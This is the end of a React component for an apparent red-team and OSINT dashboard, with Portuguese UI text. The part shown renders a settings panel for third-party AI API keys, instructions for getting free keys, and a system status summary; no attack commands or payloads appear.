                        style={{ background: `${t.color}11`, border: `1px solid ${t.color}33`, color: t.color, borderRadius: 4, padding: "2px 8px", cursor: "pointer", fontSize: 9, fontFamily: "monospace" }}>
                        Ask AI
                      </button>
                    </div>
                    <div style={{ color: "#555", fontSize: 10, fontFamily: "monospace", marginBottom: 7 }}>{t.d}</div>
                    <code style={{ color: "#777", fontSize: 10, fontFamily: "monospace", background: "rgba(0,0,0,.4)", padding: "3px 7px", borderRadius: 4, display: "block", wordBreak: "break-all" }}>{t.c}</code>
                  </div>
                ))}
              </div>
            </Panel>
          </div>
        )}

        {/* ════════════════════ SETTINGS ════════════════════ */}
        {tab === "settings" && (
          <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr", gap: 16, maxWidth: 1000 }}>
            <Panel>
              <SectionTitle icon="🔑" title="API KEYS CONFIGURATION" sub="As chaves ficam apenas na memória desta sessão (não são salvas)" color="#f59e0b" />
              {Object.entries(AI_PROVIDERS).filter(([pid]) => pid !== "anthropic").map(([pid, prov]) => (
                <div key={pid} style={{ marginBottom: 18 }}>
                  <div style={{ display: "flex", justifyContent: "space-between", alignItems: "center", marginBottom: 6 }}>
                    <label style={{ color: prov.color, fontFamily: "monospace", fontSize: 12, fontWeight: 700 }}>{prov.icon} {prov.name}</label>
                    <a href={prov.keyUrl} target="_blank" rel="noreferrer" style={{ color: "#555", fontSize: 10, fontFamily: "monospace" }}>
                      Obter key gratuita →
                    </a>
                  </div>
                  <input
                    type="password"
                    value={apiKeys[pid] || ""}
                    onChange={e => setApiKeys(k => ({ ...k, [pid]: e.target.value }))}
                    placeholder={`${prov.name} API Key (${prov.keyUrl?.split("/")[2]})`}
                    style={{ width: "100%", background: "rgba(0,0,0,.5)", border: `1px solid ${apiKeys[pid] ? prov.color + "55" : "rgba(255,255,255,.1)"}`, borderRadius: 7, padding: "9px 13px", color: "#ccc", fontFamily: "monospace", fontSize: 12 }}
                  />
                  <div style={{ color: "#333", fontSize: 9, fontFamily: "monospace", marginTop: 4 }}>
                    {prov.models.length} modelos disponíveis · {prov.free ? "Free tier" : "Paid"}
                  </div>
                </div>
              ))}
              <button onClick={saveSettings} style={{ width: "100%", background: settingsSaved ? "rgba(16,185,129,.15)" : "rgba(0,212,255,.08)", border: `1px solid ${settingsSaved ? "#10b981" : "#00d4ff"}`, color: settingsSaved ? "#10b981" : "#00d4ff", borderRadius: 8, padding: "10px", cursor: "pointer", fontFamily: "monospace", fontWeight: 700, fontSize: 13 }}>
                {settingsSaved ? "✓ CONFIGURAÇÕES SALVAS" : "SALVAR CONFIGURAÇÕES"}
              </button>
            </Panel>

            <div style={{ display: "flex", flexDirection: "column", gap: 12 }}>
              <Panel>
                <SectionTitle icon="📚" title="COMO OBTER API KEYS GRATUITAS" color="#10b981" />
                {[
                  { name: "Groq (RECOMENDADO)", color: "#f72585", steps: ["1. Acesse console.groq.com", "2. Crie uma conta gratuita", "3. Settings → API Keys → Create", "4. Copie e cole acima", "Limite: 14.400 req/dia · Muito rápido!"] },
                  { name: "OpenRouter", color: "#7c3aed", steps: ["1. Acesse openrouter.ai", "2. Sign up com Google/GitHub", "3. Keys → Create Key", "4. Modelos grátis disponíveis", "Modelos :free sem limite!"] },
                  { name: "HuggingFace", color: "#ff9d00", steps: ["1. Acesse huggingface.co", "2. Settings → Access Tokens", "3. New token → Read", "4. Cole acima", "Inference API gratuita"] },
                ].map((p, i) => (
                  <div key={i} style={{ marginBottom: 14, padding: 12, background: `${p.color}08`, border: `1px solid ${p.color}22`, borderRadius: 8 }}>
                    <div style={{ color: p.color, fontFamily: "monospace", fontSize: 11, fontWeight: 700, marginBottom: 7 }}>{p.name}</div>
                    {p.steps.map((s, j) => <div key={j} style={{ color: "#666", fontSize: 10, fontFamily: "monospace", padding: "2px 0" }}>{s}</div>)}
                  </div>
                ))}
              </Panel>

              <Panel>
                <SectionTitle icon="ℹ️" title="STATUS DO SISTEMA" color="#06b6d4" />
                <div style={{ display: "flex", flexDirection: "column", gap: 6 }}>
                  {[
                    { l: "Anthropic Claude (built-in)", v: "● ATIVO", c: "#10b981" },
                    { l: "Groq API", v: apiKeys.groq ? "● CONFIGURADO" : "○ SEM KEY", c: apiKeys.groq ? "#10b981" : "#444" },
                    { l: "OpenRouter API", v: apiKeys.openrouter ? "● CONFIGURADO" : "○ SEM KEY", c: apiKeys.openrouter ? "#10b981" : "#444" },
                    { l: "HuggingFace API", v: apiKeys.huggingface ? "● CONFIGURADO" : "○ SEM KEY", c: apiKeys.huggingface ? "#10b981" : "#444" },
                    { l: `Total Agents`, v: `${Object.keys(AGENTS).length - 1} ativos`, c: "#00d4ff" },
                    { l: "Red Team Tools", v: `${totalTools} catalogados`, c: "#ef4444" },
                    { l: "OSINT APIs", v: `${OSINT_APIS.length} integradas`, c: "#f59e0b" },
                    { l: "Auto-select Mode", v: autoSelect ? "ATIVADO" : "DESATIVADO", c: autoSelect ? "#00ff88" : "#555" },
                  ].map((item, i) => (
                    <div key={i} style={{ display: "flex", justifyContent: "space-between", padding: "5px 0", borderBottom: "1px solid rgba(255,255,255,.03)" }}>
                      <span style={{ color: "#555", fontFamily: "monospace", fontSize: 11 }}>{item.l}</span>
                      <span style={{ color: item.c, fontFamily: "monospace", fontSize: 11, fontWeight: 700 }}>{item.v}</span>
                    </div>
                  ))}
                </div>
              </Panel>
            </div>
          </div>
        )}

      </div>

      {/* Footer */}
      <div style={{ borderTop: "1px solid rgba(255,255,255,.04)", padding: "8px 20px", display: "flex", justifyContent: "space-between", fontSize: 9, color: "#222", fontFamily: "monospace" }}>
        <span>NEXUS INTELLIGENCE PLATFORM v4.0 · RED TEAM EDITION · FOR AUTHORIZED USE ONLY · EDUCATIONAL & RESEARCH PURPOSES</span>
        <div style={{ display: "flex", gap: 14 }}>
          <span>{Object.keys(AGENTS).length - 1} AGENTS</span>
          <span>{totalTools} TOOLS</span>
          <span>{OSINT_APIS.length} APIS</span>
          <span style={{ color: "#10b981" }}>● SYSTEMS NOMINAL</span>
        </div>
      </div>
    </div>
  );
}
